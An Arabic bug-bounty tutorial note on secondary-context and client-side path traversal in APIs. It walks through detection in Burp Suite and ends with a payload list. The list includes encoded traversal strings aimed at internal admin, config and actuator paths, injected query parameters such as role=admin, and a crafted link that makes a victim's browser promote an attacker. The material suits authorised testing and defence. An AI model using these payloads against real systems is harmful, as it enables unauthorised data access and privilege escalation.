> 🧭 **Obsidian Navigation**: [[README|🏠 الرئيسية]] / [[06-api-and-modern-web/README|🚀 واجهات الـ API والويب الحديث]] / [[06-api-and-modern-web/01-rest-api/README|📁 01-rest-api]] / [[06-api-and-modern-web/01-rest-api/secondary-context-and-cspt|🔗 تخطي المسارات في سياق الـ API و CSPT]]

---

# 🔗 تخطي المسارات في سياق الـ API الخلفي والعميل (Secondary-Context Path Traversal, CSPT & API10)

> **المرحلة**: 06.1 | **تصنيف OWASP**: API10:2023 & API4:2023 | **الخطورة**: High / Critical | **متوسط المكافأة**: \$2,000 - \$10,000

---

## 📌 1. تعريف الثغرة وآلية عملها التقنية (Definition & Core Concept)

في الأنظمة الحديثة المبنية على **Microservices (الخدمات المصغرة)** وتطبيقات **Single Page Applications (React/Vue/Angular)**، لا يتصل السيرفر الأمامي بقاعدة البيانات مباشرة، بل يأخذ المُعرّف (ID) الذي أرسلته أنت ويدمجه داخل **رابط طلب HTTP داخلي** يرسله لخدمة داخلية أخرى!

### أ) تخطي المسارات في السياق الثانوي للخادم (Server-Side Secondary-Context Path Traversal)
عندما ترسل طلباً عادياً مثل:
`GET /api/v1/user/invoice?id=105`
يقوم السيرفر الأمامي في الخلفية بعمل طلب داخلي إلى ميكروسيرفس الفواتير:
`http://internal-billing-service.local/api/invoices/105`
إذا لم يقم السيرفر بفلترة علامات الرجوع للخلف `../` داخل معامل `id`، يمكنك إرسال:
`GET /api/v1/user/invoice?id=../../admin/all_users`
ليتحول الطلب الداخلي في الخلفية إلى:
`http://internal-billing-service.local/api/admin/all_users` 🔥

### ب) تخطي المسارات في جانب العميل (Client-Side Path Traversal - CSPT)
يحدث عندما يأخذ كود JavaScript في متصفح الضحية معاملاً من الرابط العلوي (مثل `https://target.com/profile?user_id=123`) ويستخدمه مباشرة لبناء رابط طلب `fetch()` في الخلفية:
`fetch("/api/v1/users/" + user_id)`
إذا أرسلت للضحية رابطاً يحتوي على:
`https://target.com/profile?user_id=../../admin/promote?target=attacker`
سيقوم متصفح الضحية (بكوكيز وصلاحيات الضحية!) بطلب المسار الإداري وتنفيذه!

```mermaid
sequenceDiagram
    autonumber
    actor Hunter as الباحث (Burp Suite)
    participant Gateway as بوابة الـ API الأمامية
    participant Internal as خدمة داخلية معزولة (Internal Microservice)

    Hunter->>Gateway: GET /api/orders?order_id=../../internal/config
    Note over Gateway: يدمج قيمة order_id مباشرة في الرابط الداخلي:<br/>http://10.0.0.5:8080/orders/../../internal/config
    Gateway->>Internal: GET /internal/config
    Internal-->>Gateway: 200 OK (بيانات الإدارة السرية ومفاتيح النظام)
    Gateway-->>Hunter: 200 OK (عرض البيانات السرية للباحث!)
```

---

## 🔍 2. الاستطلاع الموجه: أين تجد هذه الثغرة؟ (Recon & Discovery)

ابحث عن هذه الأماكن الثلاثة في أي تطبيق ويب أو API:
1. **أي معامل يمثل معرّفاً يدمج في مسار (ID, UUID, Username, City, Category)**:
   - خصوصاً عندما ترى أن تغيير القيمة إلى نص عشوائي يرجع خطأ `404 Not Found` بصيغة JSON مختلفة عن صفحة 404 العادية للموقع (مما يدل أن الرد قادم من سيرفر داخلي آخر!).
2. **معاملات الـ Webhooks والتكامل مع خدمات الطرف الثالث (API10:2023 - Unsafe Consumption of APIs)**:
   - ميزات مثل: "ربط مع Slack / GitHub / Stripe / Jira".
3. **معاملات التحكم بعدد النتائج (API4:2023 - Unrestricted Resource Consumption)**:
   - معاملات التقسيم والصفحات: `?limit=10&offset=0` أو `?page_size=20`.

---

## 💥 3. كيفية الاكتشاف والاستغلال خطوة بخطوة في Burp Suite

### الخطوة 1: الفحص المنطقي للحقن والتطبيع (Normalization Probe)
لنفترض أن لديك الطلب التالي الذي يعمل بشكل طبيعي ويرجع بيانات المستخدم رقم `105`:
```http
GET /api/v1/users/details?user_id=105 HTTP/1.1
Host: api.target.com
Authorization: Bearer eyJhbG...
```
لاختبار ما إذا كان `user_id` يوضع داخل مسار URL داخلي، نحقن مساراً وهمياً ثم نلغيه بـ `/..`:
```http
GET /api/v1/users/details?user_id=105/../105 HTTP/1.1
Host: api.target.com
```
*(أو بترميز الـ URL: `user_id=105%2f..%2f105`)*

- **النتيجة الذهبية**: إذا رجع السيرفر **نفس بيانات المستخدم `105` بنجاح (`200 OK`)** بدلاً من رسالة خطأ "Invalid ID"، فهذا يثبت بنسبة 100% أن السيرفر يدمج قيمة `user_id` داخل مسار URL داخلي ويقوم بتطبيعه!

---

### الخطوة 2: استكشاف المسارات الداخلية الخلفية
الآن نخرج خطوة أو خطوتين للخلف لاكتشاف ما يوجد على السيرفر الداخلي:
```http
GET /api/v1/users/details?user_id=..%2f..%2fadmin%2fusers HTTP/1.1
Host: api.target.com
```
أو لتمرير معاملات إضافية للسيرفر الداخلي (Parameter Injection via `#` or `?` or `&`):
```http
GET /api/v1/users/details?user_id=105%3fadmin=true%26debug=1 HTTP/1.1
Host: api.target.com
```
*(حيث `%3f` هي علامة `?` و `%26` هي علامة `&`، مما يجعل السيرفر الداخلي يقرأها كمعاملات إضافية موثوقة!).*

---

### الخطوة 3: استغلال استهلاك الموارد غير المقيد (API4:2023 - Pagination & Mass Harvesting)
في طلبات عرض القوائم، جرب التلاعب بمعاملات الحد الأقصى:
```http
GET /api/v1/transactions?page=1&limit=100000 HTTP/1.1
Host: api.target.com
```
- إذا استجاب السيرفر بإرجاع 100,000 عملية دفعة واحدة أو توقف عن العمل (Time out)، فهذه ثغرة **Unrestricted Resource Consumption / Mass Data Harvesting**.

---

## 🛠️ 4. ترسانة الحمولات وطرق التجاوز (Payloads & Bypasses Arsenal)

```
# 1. حمولات التأكد من وجود Secondary-Context Path Traversal (يجب أن ترجع نفس نتيجة 123)
123/../123
123%2f..%2f123
123%252f..%252f123
./123

# 2. حمولات الخروج للمسارات الداخلية (Internal API Traversal)
..%2fadmin
..%2f..%2finternal%2fconfig
..%2f..%2factuator%2fenv
..%2f..%2fswagger.json
..%2f..%2fgraphql

# 3. حقن معاملات إضافية في الطلب الداخلي (Query Parameter Injection)
123%26role=admin
123%3fadmin=true%26internal=1
123%23

# 4. حمولات تخطي المسار في المسار الرئيسي نفسه (URL Path Encoding)
GET /api/v1/public/..%2fadmin/users HTTP/1.1
GET /api/v1/public/%2e%2e/admin/users HTTP/1.1
```

